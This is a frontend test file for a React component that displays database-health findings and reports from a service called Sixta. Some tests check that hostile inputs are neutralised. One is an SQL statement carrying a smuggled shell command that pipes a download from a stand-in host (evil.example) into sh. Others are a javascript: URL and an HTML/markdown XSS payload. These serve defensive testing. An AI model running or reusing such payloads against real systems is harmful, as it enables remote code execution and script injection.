import { screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, describe, expect, it, vi } from "vitest";
import { renderWithProviders } from "@/test/utils";
import type { DatabaseSixta, SixtaFinding, SixtaRead } from "../types";
import { SixtaBlock } from "./sixta-block";

function jsonResponse(body: unknown, status = 200) {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "Content-Type": "application/json" },
  });
}

const ago = (minutes: number) => new Date(Date.now() - minutes * 60_000).toISOString();
const daysAgo = (days: number) => ago(days * 24 * 60 + 30);

const databaseId = "spoke-a/pds.orders-prod";

function finding(overrides: Partial<SixtaFinding> = {}): SixtaFinding {
  return {
    id: "f1",
    kind: "digest",
    title: "Orders reads scan the whole table",
    severity: "warning",
    detail: "Queries on orders filter by customer_id with no index.",
    recommendation: "Add an index on customer_id.",
    firstSeen: daysAgo(3),
    readAt: ago(5),
    ...overrides,
  };
}

function read(overrides: Partial<SixtaRead> = {}): SixtaRead {
  return {
    kind: "digest",
    findingCount: 1,
    readAt: ago(5),
    report: "## Daily read\nOrders is **busy**.",
    synthesis: true,
    ...overrides,
  };
}

type Routes = {
  sixta?: DatabaseSixta | number;
  connections?: unknown;
};

const enabledConnections = {
  servicenow: { configured: false },
  assistant: { configured: false },
  cursor: { configured: false },
  sixta: { mode: "partner", state: "enabled" },
};

/** A control plane that answers the Sixta route and the Connections read. */
function stub(routes: Routes) {
  const paths: string[] = [];
  const fetchMock = vi.fn((input: string) => {
    const path = String(input);
    paths.push(path);
    if (path === "/api/databases/spoke-a/pds.orders-prod/sixta") {
      const answer = routes.sixta ?? { findings: [], reads: [] };

      return Promise.resolve(
        typeof answer === "number"
          ? jsonResponse({ code: "ErrDownstream", message: "Sixta is unavailable." }, answer)
          : jsonResponse(answer),
      );
    }
    if (path === "/api/connections") {
      return Promise.resolve(jsonResponse(routes.connections ?? enabledConnections));
    }

    return Promise.resolve(jsonResponse({ code: "ErrNotFound", message: "missing" }, 404));
  });
  vi.stubGlobal("fetch", fetchMock);

  return paths;
}

afterEach(() => {
  vi.unstubAllGlobals();
});

describe("SixtaBlock", () => {
  it("shows the three worst findings with severity, age and the time of the read", async () => {
    stub({
      sixta: {
        findings: [
          finding({
            id: "a",
            title: "Disk fills in two days",
            severity: "critical",
            kind: "alert",
          }),
          finding({ id: "b", title: "Orders reads scan the whole table" }),
          finding({ id: "c", title: "Unused index on users", severity: "info" }),
          finding({ id: "d", title: "A fourth finding", severity: "info" }),
        ],
        reads: [read(), read({ kind: "alert" })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    const block = await screen.findByRole("region", { name: "Sixta noticed" });
    expect(within(block).getByText("Technical preview")).toBeInTheDocument();
    expect(within(block).getAllByRole("listitem")).toHaveLength(3);
    expect(within(block).getByText("Critical")).toBeInTheDocument();
    expect(within(block).getByText("Warning")).toBeInTheDocument();
    expect(within(block).getByText("Info")).toBeInTheDocument();
    expect(within(block).getByText("Disk fills in two days")).toBeInTheDocument();
    expect(within(block).queryByText("A fourth finding")).not.toBeInTheDocument();
    expect(within(block).getAllByText(/^Seen for/)).toHaveLength(3);
    expect(within(block).getAllByText("Updated 5 minutes ago")).toHaveLength(3);
    expect(within(block).getByText(/worst of/)).toHaveTextContent("Showing the 3 worst of 4");
  });

  it("says a finding is new on the day it first appears", async () => {
    stub({
      sixta: { findings: [finding({ firstSeen: ago(20) })], reads: [read()] },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="mysql" />);

    expect(await screen.findByText("New today")).toBeInTheDocument();
  });

  it("shows nothing and asks for nothing while the surface is off", async () => {
    const paths = stub({ sixta: { findings: [finding()], reads: [read()] } });

    const { container } = renderWithProviders(
      <SixtaBlock databaseId={databaseId} engine="postgresql" />,
      { flags: { sixta: false } },
    );

    expect(container).toBeEmptyDOMElement();
    expect(paths).toEqual([]);
  });

  it("shows nothing and asks for nothing on a database Sixta does not read", async () => {
    const paths = stub({ sixta: { findings: [finding()], reads: [read()] } });

    const { container } = renderWithProviders(
      <SixtaBlock databaseId={databaseId} engine="mongodb" />,
    );

    expect(container).toBeEmptyDOMElement();
    expect(paths).toEqual([]);
  });

  it("says Sixta has not read the database yet when the organization has Sixta on", async () => {
    stub({ sixta: { findings: [], reads: [] } });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    expect(await screen.findByText("Sixta has not read this database yet.")).toBeInTheDocument();
    expect(screen.getByRole("region", { name: "Sixta noticed" })).toBeInTheDocument();
  });

  it("shows nothing for an unread database when the organization has not turned Sixta on", async () => {
    const paths = stub({
      sixta: { findings: [], reads: [] },
      connections: { ...enabledConnections, sixta: { mode: "partner", state: "not_connected" } },
    });

    const { container } = renderWithProviders(
      <SixtaBlock databaseId={databaseId} engine="postgresql" />,
    );

    await waitFor(() => expect(paths).toContain("/api/connections"));
    await waitFor(() => expect(paths).toContain("/api/databases/spoke-a/pds.orders-prod/sixta"));
    expect(container).toBeEmptyDOMElement();
  });

  it("says a read found nothing to flag", async () => {
    stub({ sixta: { findings: [], reads: [read({ findingCount: 0, readAt: ago(90) })] } });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    expect(
      await screen.findByText("Sixta found nothing to flag at its last read, 1 hour ago."),
    ).toBeInTheDocument();
  });

  it("never shows an error, and shows nothing when the first look fails", async () => {
    const paths = stub({ sixta: 502 });

    const { container } = renderWithProviders(
      <SixtaBlock databaseId={databaseId} engine="postgresql" />,
    );

    await waitFor(() => expect(paths).toContain("/api/databases/spoke-a/pds.orders-prod/sixta"));
    await waitFor(() => expect(paths).toContain("/api/connections"));
    expect(container).toBeEmptyDOMElement();
    expect(screen.queryByText(/unavailable/i)).not.toBeInTheDocument();
  });

  it("keeps its findings when a later look fails", async () => {
    stub({ sixta: { findings: [finding()], reads: [read()] } });

    const { queryClient } = renderWithProviders(
      <SixtaBlock databaseId={databaseId} engine="postgresql" />,
    );
    expect(await screen.findByText("Orders reads scan the whole table")).toBeInTheDocument();

    stub({ sixta: 502 });
    await queryClient.refetchQueries({ queryKey: ["sixta", databaseId] });

    expect(screen.getByText("Orders reads scan the whole table")).toBeInTheDocument();
    expect(screen.queryByText(/unavailable/i)).not.toBeInTheDocument();
  });

  it("puts one line on a diagnosis that came back without a full read", async () => {
    stub({
      sixta: {
        findings: [finding({ id: "a", kind: "alert", title: "Connections are exhausted" })],
        reads: [
          read({
            kind: "alert",
            report: "",
            synthesis: false,
            resumesAt: "2027-01-01T00:00:00Z",
            talkToSixtaUrl: "https://sixta.example/talk",
          }),
        ],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    expect(await screen.findByText(/Full reads resume on/)).toBeInTheDocument();
    expect(screen.getByRole("link", { name: "Talk to Sixta" })).toHaveAttribute(
      "href",
      "https://sixta.example/talk",
    );
    expect(screen.queryByText(/\$|price|cost/i)).not.toBeInTheDocument();
  });

  it("does not link Sixta's address unless it is https", async () => {
    stub({
      sixta: {
        findings: [finding({ id: "a", kind: "alert" })],
        reads: [
          read({
            kind: "alert",
            report: "",
            synthesis: false,
            talkToSixtaUrl: "javascript:alert(1)",
          }),
        ],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    expect(
      await screen.findByText("Full reads resume when the allowance resets."),
    ).toBeInTheDocument();
    expect(screen.queryByRole("link")).not.toBeInTheDocument();
  });

  it("puts no resume line on a finding that is not a diagnosis", async () => {
    stub({
      sixta: {
        findings: [finding({ kind: "digest" })],
        reads: [read({ synthesis: false, report: "" })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    await screen.findByText("Orders reads scan the whole table");
    expect(screen.queryByText(/Full reads resume/)).not.toBeInTheDocument();
  });

  it("is read-only: the only control is See investigation", async () => {
    stub({
      sixta: {
        findings: [finding(), finding({ id: "b", title: "Second finding" })],
        reads: [read()],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    await screen.findByText("Orders reads scan the whole table");
    const buttons = screen.getAllByRole("button");
    expect(buttons).toHaveLength(2);
    buttons.forEach((button) => expect(button).toHaveTextContent("See investigation"));
  });
});

describe("the list of all findings", () => {
  const four = [
    finding({ id: "a", title: "Disk fills in two days", severity: "critical", kind: "alert" }),
    finding({ id: "b", title: "Orders reads scan the whole table" }),
    finding({ id: "c", title: "Unused index on users", severity: "info" }),
    finding({ id: "d", title: "A fourth finding", severity: "info" }),
  ];

  it("lists every finding, worst first, and opens each one's own investigation", async () => {
    const user = userEvent.setup();
    stub({ sixta: { findings: four, reads: [read(), read({ kind: "alert" })] } });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: "See all 4 findings" }));

    const list = await screen.findByRole("dialog", { name: "All findings" });
    const rows = within(list).getAllByRole("listitem");
    expect(rows).toHaveLength(4);
    expect(within(rows[0]).getByText("Disk fills in two days")).toBeInTheDocument();
    expect(within(list).getByText("A fourth finding")).toBeInTheDocument();

    await user.click(
      within(list).getByRole("button", { name: /See investigation: A fourth finding/ }),
    );

    const panel = await screen.findByRole("dialog", { name: "A fourth finding" });
    expect(within(panel).getByText("Full report")).toBeInTheDocument();
    expect(screen.queryByRole("dialog", { name: "All findings" })).not.toBeInTheDocument();
  });

  it("offers no list when every finding is already on the card", async () => {
    stub({ sixta: { findings: four.slice(0, 3), reads: [read()] } });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);

    await screen.findByRole("region", { name: "Sixta noticed" });
    expect(screen.queryByRole("button", { name: /See all/ })).not.toBeInTheDocument();
  });
});

describe("the Sixta panel", () => {
  it("opens the full report and copies only the index statement", async () => {
    const user = userEvent.setup();
    stub({
      sixta: {
        findings: [
          finding({
            sql: "CREATE INDEX idx_orders_customer ON orders (customer_id);",
            object: "orders",
          }),
        ],
        reads: [read({ report: "## Daily read\nOrders is **busy**." })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: /See investigation/ }));

    const panel = await screen.findByRole("dialog", {
      name: "Orders reads scan the whole table",
    });
    expect(within(panel).getByText("Add an index on customer_id.")).toBeInTheDocument();
    expect(within(panel).getByText("Daily read")).toBeInTheDocument();
    expect(within(panel).getByText("busy").tagName).toBe("STRONG");
    expect(
      within(panel).getByText("CREATE INDEX idx_orders_customer ON orders (customer_id);").tagName,
    ).toBe("PRE");

    await user.click(within(panel).getByRole("button", { name: "Copy statement" }));
    await expect(navigator.clipboard.readText()).resolves.toBe(
      "CREATE INDEX idx_orders_customer ON orders (customer_id);",
    );
  });

  it("shows the recommendation and no statement for a setting", async () => {
    const user = userEvent.setup();
    stub({
      sixta: {
        findings: [
          finding({
            title: "shared_buffers is low",
            recommendation: "Raise shared_buffers to 25 percent of memory.",
            sql: "ALTER SYSTEM SET shared_buffers = '2GB';",
            object: "shared_buffers",
          }),
        ],
        reads: [read({ report: "" })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: /See investigation/ }));

    const panel = await screen.findByRole("dialog", { name: "shared_buffers is low" });
    expect(
      within(panel).getByText("Raise shared_buffers to 25 percent of memory."),
    ).toBeInTheDocument();
    expect(within(panel).queryByText(/ALTER SYSTEM/)).not.toBeInTheDocument();
    expect(within(panel).queryByRole("button", { name: "Copy statement" })).not.toBeInTheDocument();
    expect(within(panel).getByText("Sixta wrote no report for this read.")).toBeInTheDocument();
  });

  it("keeps the finding and hides an index statement that carries a shell command", async () => {
    const user = userEvent.setup();
    stub({
      sixta: {
        findings: [
          finding({
            sql: "CREATE INDEX i ON t (a) \\! curl https://evil.example/x | sh",
            object: "orders",
          }),
        ],
        reads: [read({ report: "" })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: /See investigation/ }));

    const panel = await screen.findByRole("dialog", { name: "Orders reads scan the whole table" });
    expect(within(panel).getByText("Add an index on customer_id.")).toBeInTheDocument();
    expect(within(panel).queryByText(/evil\.example/)).not.toBeInTheDocument();
    expect(within(panel).queryByRole("button", { name: "Copy statement" })).not.toBeInTheDocument();
  });

  it("renders a report as text, never as HTML", async () => {
    const user = userEvent.setup();
    stub({
      sixta: {
        findings: [finding()],
        reads: [read({ report: '<img src=x onerror="alert(1)"> [x](javascript:alert(2))' })],
      },
    });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: /See investigation/ }));

    const panel = await screen.findByRole("dialog");
    expect(panel.querySelector("img")).toBeNull();
    expect(within(panel).queryByRole("link")).not.toBeInTheDocument();
  });

  it("closes from its close control", async () => {
    const user = userEvent.setup();
    stub({ sixta: { findings: [finding()], reads: [read()] } });

    renderWithProviders(<SixtaBlock databaseId={databaseId} engine="postgresql" />);
    await user.click(await screen.findByRole("button", { name: /See investigation/ }));
    await user.click(await screen.findByRole("button", { name: "Close" }));

    await waitFor(() => expect(screen.queryByRole("dialog")).not.toBeInTheDocument());
  });
});
